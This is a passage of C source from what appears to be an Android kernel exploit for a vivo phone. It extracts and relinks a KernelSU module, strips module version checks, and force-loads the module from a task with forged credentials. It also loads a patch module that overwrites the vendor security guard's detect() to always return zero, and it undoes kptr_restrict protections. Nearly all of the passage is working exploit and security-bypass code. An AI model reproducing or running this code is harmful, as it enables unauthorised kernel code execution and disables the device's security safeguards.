    *consumed = (size_t)zs.total_in;
    inflateEnd(&zs);
    return zr == Z_STREAM_END ? 0 : -1;
}

static int ksu_probe_elf(const unsigned char *in, size_t in_len)
{
    unsigned char head[4];
    z_stream zs;
    int zr, ok = 0;

    memset(&zs, 0, sizeof zs);
    if (inflateInit2(&zs, -15) != Z_OK)
        return 0;
    zs.next_in = (Bytef *)in;
    zs.avail_in = in_len > 0x40000000u ? 0x40000000u : (uInt)in_len;
    zs.next_out = head;
    zs.avail_out = sizeof head;
    zr = inflate(&zs, Z_NO_FLUSH);
    if ((zr == Z_OK || zr == Z_STREAM_END || zr == Z_BUF_ERROR) &&
        zs.avail_out == 0 && memcmp(head, "\177ELF", 4) == 0)
        ok = 1;
    inflateEnd(&zs);
    return ok;
}

/* Runs of 4 KiB windows whose byte distribution looks compressed.  The
 * rust-embed streams are the largest such runs, but keep a few in case a
 * neighbouring table merges into the top one. */
struct ksu_run {
    size_t start, len;
};

static int ksu_hot_runs(const unsigned char *b, size_t len,
                        struct ksu_run *out, int max)
{
    enum { WIN = 4096, MAX_RUNS = 32 };
    struct ksu_run all[MAX_RUNS];
    size_t p, run = 0, run_start = 0;
    int n = 0, i, j;

    for (p = 0; p + WIN <= len; p += WIN) {
        unsigned short hist[256] = {0};
        unsigned maxc = 0, k;

        for (k = 0; k < WIN; k++) {
            unsigned c = ++hist[b[p + k]];

            if (c > maxc)
                maxc = c;
        }
        if (maxc < WIN / 32) {
            if (!run)
                run_start = p;
            run++;
            continue;
        }
        if (run >= 8 && n < MAX_RUNS) {
            all[n].start = run_start;
            all[n].len = run * WIN;
            n++;
        }
        run = 0;
    }
    if (run >= 8 && n < MAX_RUNS) {
        all[n].start = run_start;
        all[n].len = run * WIN;
        n++;
    }
    for (i = 1; i < n; i++) {
        struct ksu_run key = all[i];

        for (j = i - 1; j >= 0 && all[j].len < key.len; j--)
            all[j + 1] = all[j];
        all[j + 1] = key;
    }
    if (n > max)
        n = max;
    for (i = 0; i < n; i++)
        out[i] = all[i];
    return n;
}

/* KMI for the embedded module and the ksud late-load.  It comes only from
 * the page selection (CVE99491_KMI); there is no profile-based derivation,
 * the user's choice is authoritative. */
static const char *ksu_kmi(void)
{
    const char *kmi = getenv("CVE99491_KMI");

    return (kmi && *kmi) ? kmi : NULL;
}

/* The page-selected KMI is the only authority.  Its kernel family (the part
 * after the last '-', e.g. android13-5.15 -> "5.15.") is exactly what an
 * embedded module must match; never guess by patch distance and never fall
 * back to another family.  The relink path still rewrites vermagic and drops
 * __versions before finit_module, so the patch level inside the family does
 * not matter. */
static int ksu_vm_score(const char *vm, const char *kmi)
{
    const char *dash;
    char prefix[32];
    size_t n;

    if (!vm || !kmi)
        return 0;
    dash = strrchr(kmi, '-');
    if (!dash || !dash[1])
        return 0;
    n = (size_t)snprintf(prefix, sizeof(prefix), "%s.", dash + 1);
    if (n == 0 || n >= sizeof(prefix))
        return 0;
    return strncmp(vm, prefix, n) == 0;
}

static int ksu_stage_from_deflate(const unsigned char *buf, size_t len,
                                  const char *kmi, const char *out_path)
{
    unsigned char *img = malloc(KSU_INFLATE_CAP);
    unsigned char *best = malloc(KSU_INFLATE_CAP);
    struct ksu_run runs[6];
    int nr, r, pass, rounds, best_score = 0;
    size_t off, used, ilen, first = (size_t)-1;
    size_t best_size = 0, best_off = 0;
    char best_vm[256] = "";

    if (!img || !best) {
        free(img);
        free(best);
        return -1;
    }
    nr = ksu_hot_runs(buf, len, runs, 6);
    if (!nr) {
        printf("[-] x: no compressed region in ksud\n");
        free(img);
        free(best);
        return -1;
    }
    /* Every run is probed; the earliest stream wins so the forward walk
     * covers all assets packed after it. */
    for (r = 0; r < nr; r++) {
        size_t lo = runs[r].start > 32768 ? runs[r].start - 32768 : 0;
        size_t hi = runs[r].start + 32768;
        size_t hit = (size_t)-1;

        if (hi > len)
            hi = len;
        /* Prefer dynamic-Huffman blocks (what libflate emits), then relax. */
        for (pass = 0; pass < 2 && hit == (size_t)-1; pass++) {
            for (off = lo; off < hi; off++) {
                int btype = (buf[off] >> 1) & 3;

                if (pass == 0 && btype != 2)
                    continue;
                if (pass == 1 && btype == 3)
                    continue;
                if (ksu_probe_elf(buf + off, len - off)) {
                    hit = off;
                    break;
                }
            }
        }
        if (hit < first)
            first = hit;
    }
    if (first == (size_t)-1) {
        printf("[-] x: no deflate-wrapped module stream (%d regions)\n", nr);
        free(img);
        free(best);
        return -1;
    }
    off = first;
    for (rounds = 0; rounds < 64 && off < len; rounds++) {
        size_t ext;
        char vm[256];

        if (ksu_inflate_raw(buf + off, len - off, img, KSU_INFLATE_CAP,
                            &ilen, &used) != 0) {
            printf("[-] x: deflate stream at %zu does not inflate\n", off);
            break;
        }
        if (ilen > 64 && ksu_elf_extent(img, ilen, &ext) == 0 && ext > 4096 &&
            ksu_embedded_vermagic(img, ext, vm, sizeof vm) == 0) {
            int score = ksu_vm_score(vm, kmi);

            printf("[x] embedded ko candidate off=%zu size=%zu vermagic=%s\n",
                   off, ext, vm);
            if (score > 0 && (!best_score || score < best_score)) {
                memcpy(best, img, ext);
                best_size = ext;
                best_off = off;
                best_score = score;
                snprintf(best_vm, sizeof(best_vm), "%s", vm);
            }
        }
        if (!used)
            break;
        off += used;
    }
    if (best_score && ksu_write_file(out_path, best, best_size) == 0) {
        printf("[x] embedded ko: off=%zu size=%zu vermagic=%s\n",
               best_off, best_size, best_vm);
        free(img);
        free(best);
        return 0;
    }
    free(img);
    free(best);
    return -1;
}

int ksu_stage_embedded_ko(const char *ksud_path)
{
    const char *kmi = ksu_kmi();
    unsigned char *buf = NULL, *best = NULL;
    size_t len = 0, best_size = 0, best_off = 0, i;
    char best_vm[256] = "";
    int matched = 0;

    if (!kmi) {
        printf("[ksu] CVE99491_KMI missing: select KMI on the page\n");
        ksu_sync();
        return -1;
    }
    /* Same stale-file problem as the staged ksud: a root-equivalent run
     * leaves a 0644 image the shell cannot replace. */
    (void)unlink(KSU_EMBEDDED_KO);
    if (!ksud_path || ksu_read_all(ksud_path, &buf, &len) != 0) {
        printf("[-] x: cannot read ksud %s\n", ksud_path ? ksud_path : "-");
        return -1;
    }
    /* Uncompressed modules (older managers): scan for a raw AArch64 ELF that
     * carries a .modinfo vermagic. */
    for (i = 1; i + 64 <= len; i++) {
        size_t ext;
        char vm[256];

        if (memcmp(buf + i, "\177ELF", 4) != 0)
            continue;
        if (ksu_elf_extent(buf + i, len - i, &ext) != 0 || ext < 4096)
            continue;
        if (ksu_embedded_vermagic(buf + i, ext, vm, sizeof vm) != 0)
            continue;
        printf("[x] embedded ko candidate off=%zu size=%zu vermagic=%s\n",
               i, ext, vm);
        /* Only the module matching the page-selected KMI may be staged; a
         * mismatched ELF is not a fallback, it is the wrong ABI. */
        if (ksu_vm_score(vm, kmi) > 0) {
            best = buf + i;
            best_size = ext;
            best_off = i;
            snprintf(best_vm, sizeof best_vm, "%s", vm);
            matched = 1;
            break;
        }
    }
    if (matched) {
        printf("[x] embedded ko: off=%zu size=%zu vermagic=%s\n", best_off,
               best_size, best_vm);
        if (ksu_write_file(KSU_EMBEDDED_KO, best, best_size) != 0) {
            free(buf);
            return -1;
        }
        printf("[x] embedded ko staged: %s\n", KSU_EMBEDDED_KO);
        free(buf);
        return 0;
    }
    /* Current managers embed the modules as rust-embed DEFLATE streams. */
    matched = ksu_stage_from_deflate(buf, len, kmi, KSU_EMBEDDED_KO);
    free(buf);
    if (matched != 0) {
        printf("[-] x: no embedded kernelsu.ko for %s\n", kmi);
        return -1;
    }
    printf("[x] embedded ko staged: %s\n", KSU_EMBEDDED_KO);
    return 0;
}

static int ksu_elf_symtab(unsigned char *buf, size_t len, Elf64_Sym **tab,
                          int *n, char **strs, size_t *strsz)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
    Elf64_Shdr *sh, *symtab = NULL, *strtab = NULL;
    int i;

    if (len < sizeof(*eh) || memcmp(eh->e_ident, ELFMAG, SELFMAG) != 0 ||
        eh->e_ident[EI_CLASS] != ELFCLASS64 ||
        eh->e_shoff == 0 || eh->e_shnum == 0)
        return -1;
    if (eh->e_shoff + (size_t)eh->e_shnum * eh->e_shentsize > len)
        return -1;
    sh = (Elf64_Shdr *)(buf + eh->e_shoff);
    for (i = 0; i < eh->e_shnum; i++) {
        if (sh[i].sh_type != SHT_SYMTAB)
            continue;
        symtab = &sh[i];
        if (sh[i].sh_link >= eh->e_shnum)
            return -1;
        strtab = &sh[sh[i].sh_link];
        break;
    }
    if (!symtab || !strtab || strtab->sh_type != SHT_STRTAB)
        return -1;
    if (symtab->sh_offset + symtab->sh_size > len ||
        strtab->sh_offset + strtab->sh_size > len)
        return -1;
    *tab = (Elf64_Sym *)(buf + symtab->sh_offset);
    *n = (int)(symtab->sh_size / sizeof(Elf64_Sym));
    *strs = (char *)(buf + strtab->sh_offset);
    *strsz = strtab->sh_size;
    return 0;
}

/* Collect the module's undefined symbol names (pointers into buf). */
static int ksu_undef_syms(unsigned char *buf, size_t len,
                          struct ksu_relink_sym *syms, int max, int *count)
{
    Elf64_Sym *tab;
    char *strs;
    size_t strsz;
    int i, n, nu = 0;

    if (ksu_elf_symtab(buf, len, &tab, &n, &strs, &strsz) != 0)
        return -1;
    for (i = 0; i < n && nu < max; i++) {
        if (tab[i].st_shndx != SHN_UNDEF || tab[i].st_name == 0)
            continue;
        if (tab[i].st_name >= strsz)
            continue;
        syms[nu].name = strs + tab[i].st_name;
        syms[nu].addr = 0;
        nu++;
    }
    *count = nu;
    return 0;
}

static int ksu_relink_rewrite(unsigned char *buf, size_t len,
                              unsigned long long slide, int *total,
                              int *patched)
{
    Elf64_Sym *tab;
    char *strs;
    size_t strsz;
    struct ksu_relink_sym syms[KSU_RELINK_MAX_SYMS];
    int i, n, nu = 0, resolved, done = 0;

    if (ksu_elf_symtab(buf, len, &tab, &n, &strs, &strsz) != 0)
        return -1;
    if (ksu_undef_syms(buf, len, syms, KSU_RELINK_MAX_SYMS, &nu) != 0)
        return -1;
    if (nu == 0)
        return 0;
    *total = nu;
    /* Every import must come from the profile's single symbol table.  The
     * table is a full-image kallsyms snapshot (link-time + slide), so the
     * relinker never reads /proc/kallsyms; a missing entry is a hard error
     * instead of relying on a kptr window that OS7 closes within ~200ms. */
    for (i = 0; i < nu; i++) {
        unsigned long long addr;

        if (cve_patch_sym_lookup(syms[i].name, &addr))
            syms[i].addr = addr + slide;
    }
    /* UBSan/CFI failure handlers are referenced at every indirect call site
     * but only run when a check fails.  Some kernels do not export the abort
     * variants, so bind them to report_ubsan_failure when it is present:
     * the module then loads and a failing check still reports instead of
     * trapping on an unresolved symbol. */
    for (i = 0; i < nu; i++) {
        unsigned long long addr;

        if (syms[i].addr ||
            strncmp(syms[i].name, "__ubsan_handle_", 15) != 0)
            continue;
        if (cve_patch_sym_lookup("report_ubsan_failure", &addr))
            syms[i].addr = addr + slide;
    }
    resolved = 0;
    for (i = 0; i < nu; i++)
        if (syms[i].addr)
            resolved++;
    /* Keep the loader log short on success: the per-symbol addresses are not
     * useful unless something is missing, and they would bury finit_module. */
    for (i = 0; i < nu; i++) {
        if (syms[i].addr == 0)
            printf("[-] ksu: relink sym %s not in profile syms\n",
                   syms[i].name);
    }
    if (resolved <= 0)
        return -1;
    for (i = 0; i < n; i++) {
        int k;

        if (tab[i].st_shndx != SHN_UNDEF || tab[i].st_name == 0)
            continue;
        for (k = 0; k < nu; k++) {
            if (syms[k].addr &&
                strcmp(strs + tab[i].st_name, syms[k].name) == 0) {
                tab[i].st_value = syms[k].addr;
                tab[i].st_shndx = SHN_ABS;
                done++;
                break;
            }
        }
    }
    *patched = done;
    return resolved == nu ? 0 : -2;
}

/* Read the kernel log through SYSLOG_ACTION_READ_ALL (CAP_SYSLOG is part of
 * the forged capability set) and print the module-loader lines.  load_module
 * reports every rejection reason there: vermagic mismatch, unresolved
 * symbol, unknown relocation or a failing module init. */
static void ksu_dump_kmsg(const char *why)
{
    static const char *const keys[] = {
        "module", "Module", "vermagic", "kernelsu", "KernelSU",
        "Unknown symbol", "reloc", "initcall", "vivo", "mkp", "MKP",
        "CFI", "taint",
    };
    char *buf = malloc(1 << 20);
    int n, printed = 0;
    char *p;

    if (!buf)
        return;
    n = (int)syscall(__NR_syslog, 3 /* SYSLOG_ACTION_READ_ALL */, buf,
                     (1 << 20) - 1);
    if (n <= 0) {
        printf("[ksu] dmesg read n=%d errno=%d (%s)\n", n, errno,
               strerror(errno));
        free(buf);
        return;
    }
    buf[n] = 0;
    printf("[ksu] ---- dmesg (%s) ----\n", why);
    for (p = buf; *p && printed < 80;) {
        char *next = strchr(p, '\n');
        size_t len = next ? (size_t)(next - p) : strlen(p);
        int hit = 0;

        for (size_t i = 0; i < sizeof keys / sizeof keys[0]; i++) {
            if (memmem(p, len, keys[i], strlen(keys[i]))) {
                hit = 1;
                break;
            }
        }
        if (hit) {
            printf("%.*s\n", (int)len, p);
            printed++;
        }
        if (!next)
            break;
        p = next + 1;
    }
    printf("[ksu] ---- dmesg end (%d lines) ----\n", printed);
    free(buf);
}

/* Print the kernel's own view of two addresses so the payload-side slide can
 * be checked: selinux_state from /proc/kallsyms (CAP_SYSLOG bypasses
 * kptr_restrict) and mkp's base from /proc/modules. */
static void ksu_dump_addrs(void)
{
    FILE *f;
    char line[512];
    int shown = 0;

    f = fopen("/proc/kallsyms", "r");
    if (f) {
        while (fgets(line, sizeof line, f)) {
            if (strstr(line, " selinux_state\n")) {
                printf("[ksu] kallsyms selinux_state: %s", line);
                shown = 1;
                break;
            }
        }
        fclose(f);
    }
    if (!shown)
        printf("[ksu] kallsyms selinux_state: unavailable\n");
    f = fopen("/proc/modules", "r");
    if (f) {
        while (fgets(line, sizeof line, f)) {
            if (strncmp(line, "mkp ", 4) == 0) {
                printf("[ksu] modules mkp: %s", line);
                break;
            }
        }
        fclose(f);
    }
}

/* Relink and load a kernelsu.ko image from this fake-cred task.  Used for
 * the app-supplied module in the old modes and for the manager's embedded
 * module when the official ksud late-load path fails. */
static int ksu_load_relink(unsigned long long slide, const char *ko)
{
    char vermagic[256] = "";
    unsigned char *buf = NULL;
    size_t len = 0;
    int patched = 0, total = 0, fd, rc, err, rr;
    int raw = getenv("CVE99491_KSU_RAW") != NULL;
    int vm_only = getenv("CVE99491_KSU_VERMAGIC_ONLY") != NULL;

    printf("[ksu] relink slide=%#llx ko=%s uid=%u euid=%u caps=%#llx\n",
           slide, ko, (unsigned)getuid(), (unsigned)geteuid(), cap_eff_now());
    ksu_dump_addrs();
    ksu_sync();

    if (ksu_read_all(ko, &buf, &len) != 0) {
        printf("[-] ksu: relink read errno=%d (%s)\n", errno, strerror(errno));
        return -1;
    }
    if (raw) {
        printf("[ksu] RAW module: keep original vermagic/__versions/relocs\n");
    } else {
        if (ksu_patch_vermagic_mem(&buf, &len, vermagic, sizeof vermagic) != 0) {
            printf("[-] ksu: profile has no usable vermagic\n");
            free(buf);
            return -1;
        }
        printf("[ksu] relink vermagic ready: %s\n", vermagic);
        {
            int drop = ksu_drop_modversion(buf, len);

            if (drop > 0)
                printf("[ksu] relink __versions: %d entries neutralised\n", drop);
        }
        if (vm_only) {
            /* ksuinit's boot path only replaces vermagic and lets the kernel
             * resolve symbols from its own ksymtab; replay that exactly. */
            printf("[ksu] vermagic-only: kernel resolves symbols itself\n");
        } else {
            rr = ksu_relink_rewrite(buf, len, slide, &total, &patched);
            printf("[ksu] relink: %d/%d undefined symbols rewritten, rc=%d\n",
                   patched, total, rr);
            ksu_sync();
            if (patched == 0) {
                free(buf);
                return -1;
            }
        }
    }
    fd = (int)syscall(__NR_memfd_create, "kernelsu-relink", 1 /* MFD_CLOEXEC */);
    if (fd < 0) {
        printf("[-] ksu: relink memfd errno=%d (%s)\n", errno, strerror(errno));
        free(buf);
        return -1;
    }
    if (write(fd, buf, len) != (ssize_t)len) {
        printf("[-] ksu: relink write errno=%d (%s)\n", errno, strerror(errno));
        free(buf);
        close(fd);
        return -1;
    }
    (void)lseek(fd, 0, SEEK_SET);
    {
        char b[16] = {0};
        int f = open("/proc/sys/kernel/modules_disabled", O_RDONLY);

        if (f >= 0) {
            (void)!read(f, b, sizeof b - 1);
            close(f);
            printf("[ksu] modules_disabled before load=%s", b);
        }
    }
    /* Try the in-memory syscall first: the file-based finit_module path
     * passes through security_kernel_read_file(), which some vendor
     * hardenings veto even with CAP_SYS_MODULE. */
    errno = 0;
    rc = (int)syscall(__NR_init_module, buf, len, "allow_shell=1");
    err = errno;
    printf("[ksu] init_module(relink)=%d errno=%d (%s)\n",
           rc, err, err ? strerror(err) : "ok");
    if (rc == 0) {
        char ctx[64] = {0};
        int cf = open("/proc/self/attr/current", O_RDONLY);

        if (cf >= 0) {
            (void)!read(cf, ctx, sizeof ctx - 1);
            close(cf);
        }
        printf("[ksu] after load uid=%u euid=%u ctx=%s\n",
               (unsigned)getuid(), (unsigned)geteuid(), ctx);
        ksu_sync();
        free(buf);
        close(fd);
        return 0;
    }
    errno = 0;
    rc = (int)syscall(__NR_finit_module, fd, "allow_shell=1", 0);
    err = errno;
    if (rc < 0) {
        /* The module already matched the page-selected KMI; this force flag
         * only bypasses the remaining vermagic/CRC gate in case the in-memory
         * patch could not update every __versions entry. */
        (void)lseek(fd, 0, SEEK_SET);
        errno = 0;
        rc = (int)syscall(__NR_finit_module, fd, "allow_shell=1", 3);
        err = errno;
        printf("[ksu] finit_module(relink,force)=%d errno=%d (%s)\n",
               rc, err, err ? strerror(err) : "ok");
        if (rc < 0)
            ksu_dump_kmsg("kernelsu load rejected");
    }
    close(fd);
    free(buf);
    printf("[ksu] finit_module(relink)=%d errno=%d (%s)\n",
           rc, err, err ? strerror(err) : "ok");
    return rc;
}

/* ---- vrpatch: turn vr's detect() into "return 0" ---------------------
 *
 * vr.ko's module-load guard is what reboots this phone when kernelsu.ko is
 * loaded from an app-origin task.  Instead of fighting the guard, deploy the
 * vrpatch.ko stage before the kernelsu handoff: it rewrites vr's detect()
 * prologue to `mov w0,#0; ret`, so the guard answers "clean" for every
 * caller afterwards.  The module's unexported text-poke symbols are resolved
 * by the in-payload relinker from /proc/kallsyms: handing the load to ksud
 * instead has rebooted the phone, while this fake-cred task loads the patch
 * module safely.  The module verifies its own read-back, writing "1"
 * to KSU_VR_RESULT on success.
 *
 * Everything is opt-in: without CVE99491_VRPATCH or a profile-provided
 * vr_detect_off the stage is skipped and the old behaviour is unchanged. */
#define KSU_VR_RESULT KSU_WORKDIR "/vr_patch_ok"

static int ksu_mod_base(const char *name, char *out, size_t cap)
{
    char line[1024];
    size_t n = strlen(name);
    FILE *f = fopen("/proc/modules", "r");

    if (!f || !cap)
        return -1;
    while (fgets(line, sizeof line, f)) {
        char *tok;

        if (strncmp(line, name, n) != 0 || line[n] != ' ')
            continue;
        for (tok = strtok(line, " \t\n"); tok; tok = strtok(NULL, " \t\n")) {
            if (tok[0] == '0' && tok[1] == 'x' && tok[2]) {
                snprintf(out, cap, "%s", tok);
                fclose(f);
                return 0;
            }
        }
    }
    fclose(f);
    return -1;
}

/* hooks_defend's text base, recovered before the patch is deployed seconds
 * later.  The module hides from /proc/modules, /proc/vmallocinfo and its
 * section files, so fall back to a kprobe/notifier-anchored scan. */
static char g_hd_base[32];

/* Defined with the hd stage further down; the base capture below reads the
 * same persistent marker. */
static int ksu_gate_marker(unsigned long long *base, int *patched);

static unsigned long long ksu_hd_coresize(void)
{
    char b[64];
    int fd = open("/sys/module/hooks_defend/coresize", O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return 0;
    n = read(fd, b, sizeof b - 1);
    close(fd);
    if (n <= 0)
        return 0;
    b[n] = 0;
    return strtoull(b, NULL, 0);
}

int ksu_capture_hd_base(unsigned long long slide)
{
    unsigned long long base, coresize;
    int patched = 0;

    if (g_hd_base[0])
        return 0;
    /* hdpatch locates hooks_defend itself through find_module(); the anchor
     * scan is only the fallback for profiles without struct module offsets
     * (and it costs tens of seconds because every word goes through the brk
     * kprobe). */
    if (cve_cfg_module_core_base_off()) {
        printf("[hd] self-locate available, skip base scan\n");
        ksu_sync();
        return 0;
    }
    /* Reuse the base recorded earlier in this boot.  The guard keeps its
     * module mapped until reboot, and /proc/modules cannot be used as the
     * gate because it prints 0 while kptr_restrict is 2. */
    if (ksu_gate_marker(&base, &patched) && base) {
        snprintf(g_hd_base, sizeof g_hd_base, "0x%llx", base);
        printf("[hd] hooks_defend base=%s (marker%s)\n", g_hd_base,
               patched ? ", patched" : "");
        ksu_sync();
        return 0;
    }
    g_hd_base[0] = 0;
    coresize = ksu_hd_coresize();
    base = cve_scan_hd_base(slide, coresize);
    if (!base) {
        printf("[hd] hooks_defend base scan failed\n");
        return -1;
    }
    snprintf(g_hd_base, sizeof g_hd_base, "0x%llx", base);
    printf("[hd] hooks_defend base=%s (scan)\n", g_hd_base);
    ksu_sync();
    return 0;
}

static int ksu_vr_base(char *out, size_t cap)
{
    return ksu_mod_base("vr", out, cap);
}

/* vr.ko is loaded late during boot on this firmware (observed four seconds
 * after the app started polling), so the exploit can outrun it.  Poll for a
 * bounded time instead of silently skipping the patch.  The bound stays
 * under the 15 s enforce watchdog window armed by ksu_child_stage. */
#define KSU_VR_WAIT_MS 12000
#define KSU_VR_POLL_MS 50

static int ksu_vr_wait_base(char *out, size_t cap)
{
    int waited = 0;

    while (ksu_vr_base(out, cap) != 0) {
        if (waited >= KSU_VR_WAIT_MS)
            return -1;
        usleep(KSU_VR_POLL_MS * 1000);
        waited += KSU_VR_POLL_MS;
    }
    return 0;
}

/* Blank the __versions entry for module_layout.  Its CRC is derived from
 * struct module, so a module built from the 5.15.178 tree can never match
 * this vivo 5.15.197 kernel ("disagrees about version of symbol
 * module_layout"), and every other import would fail the same way.
 *
 * MODULE_INIT_IGNORE_MODVERSIONS is no way out either: it zeroes the
 * __versions index and check_version() then calls try_to_force_load(), which
 * returns -ENOEXEC without a single printk when CONFIG_MODULE_FORCE_LOAD is
 * off (GKI).
 *
 * Blank every entry name instead.  The kernel then takes the "no symbol
 * version for <sym>" fallback in check_version(), warns once and loads --
 * the same path kernelsu.ko takes (its __versions section is empty).  Only
 * the name bytes change, so the section layout stays byte-for-byte
 * identical. */
#define KSU_MODVERSION_ENTRY 64 /* unsigned long crc + name[MODULE_NAME_LEN] */

static int ksu_drop_modversion(unsigned char *img, size_t len)
{
    size_t idx, off, slen, i;
    int n = 0;

    if (ksu_elf_section(img, len, "__versions", &idx, &off, &slen) != 0)
        return -1;
    for (i = 0; i + KSU_MODVERSION_ENTRY <= slen; i += KSU_MODVERSION_ENTRY) {
        char *name = (char *)img + off + i + sizeof(unsigned long);

        name[0] = '\0';
        n++;
    }
    return n ? n : -1;
}

/* Load a .ko staged on disk from this very task: resolve undefined symbols
 * to their kallsyms addresses and hand the image to finit_module through a
 * memfd.  Doing the load here (fake cred, euid != 0) keeps vr's module-load
 * guard quiet; delegating it to ksud has rebooted the phone. */
static int ksu_load_ko_direct(const char *ko, const char *params,
                              unsigned long long slide)
{
    unsigned char *buf = NULL;
    size_t len = 0;
    char vermagic[256] = "";
    int total = 0, patched = 0, fd, rc, err, rr;

    if (ksu_read_all(ko, &buf, &len) != 0) {
        printf("[-] vr: read %s errno=%d (%s)\n", ko, errno, strerror(errno));
        return -1;
    }
    /* Patch the vermagic in memory: the app-pushed ko is not writable from
     * this task (shell-owned 0644, no CAP_DAC_OVERRIDE), and a mismatch is
     * what finit_module reports as ENOEXEC (-8). */
    if (ksu_patch_vermagic_mem(&buf, &len, vermagic, sizeof vermagic) == 0) {
        printf("[vr] vermagic ready: %s\n", vermagic);
    } else {
        printf("[-] vr: profile has no usable vermagic\n");
        free(buf);
        return -1;
    }
    ksu_sync();
    {
        int drop = ksu_drop_modversion(buf, len);

        if (drop > 0)
            printf("[vr] __versions: %d entries neutralised\n", drop);
        else
            printf("[vr] __versions: empty, nothing to neutralise\n");
    }
    rr = ksu_relink_rewrite(buf, len, slide, &total, &patched);
    printf("[vr] relink: %d/%d undefined symbols rewritten, rc=%d\n",
           patched, total, rr);
    ksu_sync();
    if (total > 0 && patched == 0) {
        free(buf);
        return -1;
    }
    fd = (int)syscall(__NR_memfd_create, "vrpatch-relink", 1);
    if (fd < 0) {
        printf("[-] vr: memfd errno=%d (%s)\n", errno, strerror(errno));
        free(buf);
        return -1;
    }
    if (write(fd, buf, len) != (ssize_t)len) {
        printf("[-] vr: memfd write errno=%d (%s)\n", errno,
               strerror(errno));
        free(buf);
        close(fd);
        return -1;
    }
    free(buf);
    (void)lseek(fd, 0, SEEK_SET);
    errno = 0;
    /* flags=0: vermagic is checked strictly (the profile supplies the exact
     * string).  The module_layout CRC entry was blanked above, so the kernel
     * warns "no symbol version for module_layout" once and loads anyway. */
    rc = (int)syscall(__NR_finit_module, fd, params, 0);
    err = errno;
    close(fd);
    printf("[vr] finit_module=%d errno=%d (%s)\n", rc, err,
           err ? strerror(err) : "ok");
    ksu_sync();
    return rc;
}

static int ksu_deploy_vrpatch(unsigned long long slide)
{
    const char *ko = getenv("CVE99491_VRPATCH");
    unsigned long long off = cve_cfg_vr_detect_off();
    unsigned long long cred_off = cve_cfg_vr_cred_off();
    char base[32], params[128];
    int ok;

    if (!ko || !*ko) {
        printf("[vr] no vrpatch module staged, skip\n");
        return 0;
    }
    if (!off) {
        printf("[vr] vr_detect_off missing in profile, skip\n");
        return 0;
    }
    if (access(ko, R_OK) != 0) {
        printf("[vr] %s unreadable, skip\n", ko);
        return 0;
    }
    /* A previous run in the same boot may have left vrpatch loaded; loading
     * it again fails with EEXIST and used to abort the whole stage before
     * kernelsu was even attempted.  The guard is already neutralised, and
     * the verdict file written by that first load is still on disk. */
    if (ksu_module_present("vrpatch")) {
        printf("[vr] vrpatch already loaded, skip\n");
        ksu_sync();
        return 0;
    }
    /* Sample kptr again here so a reset that landed while the child read the
     * module is stamped right before /proc/modules is parsed for vr base. */
    {
        struct timespec ts;

        clock_gettime(CLOCK_MONOTONIC, &ts);
        printf("[kptr-pre-vr] t=%lld v=%d\n",
               (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000,
               read_int_file("/proc/sys/kernel/kptr_restrict"));
        ksu_sync();
    }
    {
        unsigned long long core_off = cve_cfg_module_core_base_off();

        if (core_off) {
            /* vrpatch resolves vr through find_module(), so userspace only
             * waits for /sys/module/vr, which kptr_restrict does not hide. */
            int waited = 0;

            while (access("/sys/module/vr", F_OK) != 0) {
                if (waited >= KSU_VR_WAIT_MS) {
                    printf("[vr] vr still not loaded, skip\n");
                    return 0;
                }
                usleep(KSU_VR_POLL_MS * 1000);
                waited += KSU_VR_POLL_MS;
            }
            printf("[vr] self-locate vr_off=%llu cred_off=%llu core_base_off=%llu\n",
                   off, cred_off, core_off);
            ksu_sync();
            snprintf(params, sizeof params,
                     "vr_off=%llu vr_cred_off=%llu mod_core_base_off=%llu",
                     off, cred_off, core_off);
        } else {
            if (ksu_vr_base(base, sizeof base) != 0) {
                printf("[vr] vr not loaded yet, waiting up to %d ms\n",
                       KSU_VR_WAIT_MS);
                ksu_sync();
                if (ksu_vr_wait_base(base, sizeof base) != 0) {
                    printf("[vr] vr still not loaded, skip\n");
                    return 0;
                }
            }
            printf("[vr] vr base=%s\n", base);
            snprintf(params, sizeof params,
                     "vr_base=%s vr_off=%llu vr_cred_off=%llu", base, off,
                     cred_off);
        }
    }
    /* The verdict file is pre-created 0666 by the shell parent in exp.c:
     * this fake cred has no CAP_DAC_OVERRIDE, so it cannot create entries in
     * the shell-owned 0771 /data/local/tmp itself.  The module only has to
     * truncate the existing inode. */
    (void)unlink(KSU_VR_RESULT);
    printf("[vr] finit_module %s %s\n", ko, params);
    ksu_sync();
    if (ksu_load_ko_direct(ko, params, slide) != 0) {
        printf("[-] vr: vrpatch load failed\n");
        ksu_sync();
        return -1;
    }
    /* The module writes the read-back verdict itself; without it we cannot
     * know whether detect() actually changed. */
    {
        char b[64] = {0};
        int f = open(KSU_VR_RESULT, O_RDONLY);

        if (f < 0) {
            printf("[-] vr: no verdict file, aborting\n");
            ksu_sync();
            return -1;
        }
        (void)!read(f, b, sizeof b - 1);
        close(f);
        ok = b[0] == '1';
        printf("[vr] verdict=%s", b);
    }
    if (!ok) {
        printf("[-] vr: patch not verified, aborting\n");
        ksu_sync();
        return -1;
    }
    printf("[+] vr: guarded checks patched (detect + cred, mov w0,#0; ret)\n");
    ksu_sync();
    return 0;
}

/* Neutralise every kptr restore store hooks_defend keeps.  The module has
 * three handlers (phmdscts / phmdop / phksop); the profile lists their
 * offsets and the two instruction words expected at each site, and
 * hdpatch.ko rewrites each store to str wzr,[x8] (keeping the branch, so the
 * kprobe handler cannot loop on a stale LR).  Sites whose
 * fingerprint does not match are skipped, so a changed vendor build cannot
 * corrupt unrelated code.  Optional: failures only leave the 5 s restore. */
#define KSU_HD_RESULT KSU_WORKDIR "/hd_patch_ok"
#define KSU_HD_MAX    3

/* Persistent record of the vendor guard handled in this boot.  It replaces
 * the /proc/modules probe: that file prints 0 for modules whose address the
 * guard hides while kptr_restrict is 2, so it cannot tell "absent" from
 * "hidden".  The manager data dir is root-owned, but this stage runs with
 * fsuid 0 in the permissive window and can write there; /data/local/tmp is
 * the fallback when the manager uses a different data directory. */
#define KSU_GATE_MARKER     "/data/adb/ksu/.gate_deny"
#define KSU_GATE_MARKER_TMP KSU_WORKDIR "/.gate_deny"

static void ksu_boot_id(char *out, size_t cap)
{
    char b[64];
    ssize_t r;
    size_t w = 0;
    int f = open("/proc/sys/kernel/random/boot_id", O_RDONLY);

    out[0] = 0;
    if (f < 0)
        return;
    r = read(f, b, sizeof b - 1);
    close(f);
    if (r <= 0)
        return;
    b[r] = 0;
